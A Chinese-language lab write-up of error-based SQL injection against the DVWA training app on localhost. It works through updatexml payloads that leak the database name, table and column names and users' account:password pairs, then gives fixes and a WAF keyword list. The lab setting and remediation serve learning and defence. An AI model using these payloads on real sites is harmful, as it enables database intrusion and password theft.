# 环境

http://127.0.0.1/dvwa/vulnerabilities/sqli/
Security Level: low（小皮面板部署，当前库名 pikachu）

# 请求

GET 提交，payload 放在 id 参数里：

```http
GET /dvwa/vulnerabilities/sqli/?id=-1%27+or+updatexml(1,concat(0x7e,database(),0x7e),1)%23&Submit=Submit HTTP/1.1
Host: 127.0.0.1
Cookie: PHPSESSID=xxx; security=low
```

- `'` → `%27`、空格 → `+`、`#` → `%23`，Burp 里直接发原始字符也行。
- 后端实际执行的 SQL 是：`SELECT first_name, last_name FROM users WHERE user_id = '$id';`
  updatexml 报错后 MySQL 把错误信息直接打印在页面上。

# Payload
```
1'           #尝试报错
1'#          #成功闭合
-1' or updatexml(1,concat(0x7e,database(),0x7e),1)#
#爆出当前数据库 → updatexml 第二参数被塞进非法字符 0x7e(~) 触发 XPATH 报错，把 database() 的值一起带出来
-1' or updatexml(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema=database()),0x7e),1)#      #表名
#→ 用 group_concat 把所有表名拼成一个字符串塞进报错回显
-1' or updatexml(1,concat(0x7e,(select column_name from information_schema.columns where table_schema=database() and table_name="users" limit 3,1),0x7e),1)#           #因为报错本身承载长度有限，如果用group_concat()连在一起了再用substr在取位置很难掌控，这里用limit一段段取出来
#→ 报错只能显示约 32 个字符，字段名一条条用 limit n,1 取
-1' or updatexml(1,concat(0x7e,(select group_concat(user,":",password) from users limit 0,1),0x7e),1)#
#→ group_concat 把账号:密码拼一起从报错带出（超出 32 位会截断，可再配合 substr 分段读）
```

# 关键响应
```
XPATH syntax error: '~pikachu~'
```

updatexml 要求第二个参数是合法的 XPATH 路径，concat 里塞了 `0x7e`（~）必然非法，
MySQL 报错并把 concat 的内容原样回显在页面上——这就是报错注入的回显通道。
结果超过 32 个字符会被截断，只显示前面的部分。

# 总结

- 报错注入的本质：把子查询塞进 updatexml（或 extractvalue）的报错路径里，靠 MySQL 的报错信息把数据"喊"出来，页面不需要正常回显位。
- `0x7e`（~）是故意塞进去的非法字符，专门用来触发 XPATH 报错，同时起分隔符作用。
- 报错信息大约只能承载 32 个字符：库名、表名短内容可以 group_concat 一次带出；长内容用 `limit n,1` 一条条取，或配合 substr 分段。
- 前置条件是页面会把 MySQL 报错显示出来，所以只要把报错关掉，这条通道就废了。

# 修复建议

1. **参数化查询（根本修复）**：不要拼接 SQL，用预编译占位，id 按整数绑定。
2. **输入校验**：id 只允许整数，非整数直接拒绝。
3. **关闭报错回显（对本关最直接）**：生产环境不把 SQL 报错打印到页面，详细错误只写服务器日志，报错注入就没有输出口。
4. **最小权限**：数据库账号只给业务需要的权限，不用 root，不给 DROP、FILE 等高风险权限。
5. **WAF/日志**：拦截 `updatexml`、`extractvalue`、`information_schema`、`concat` 等特征并告警，作为额外一层。
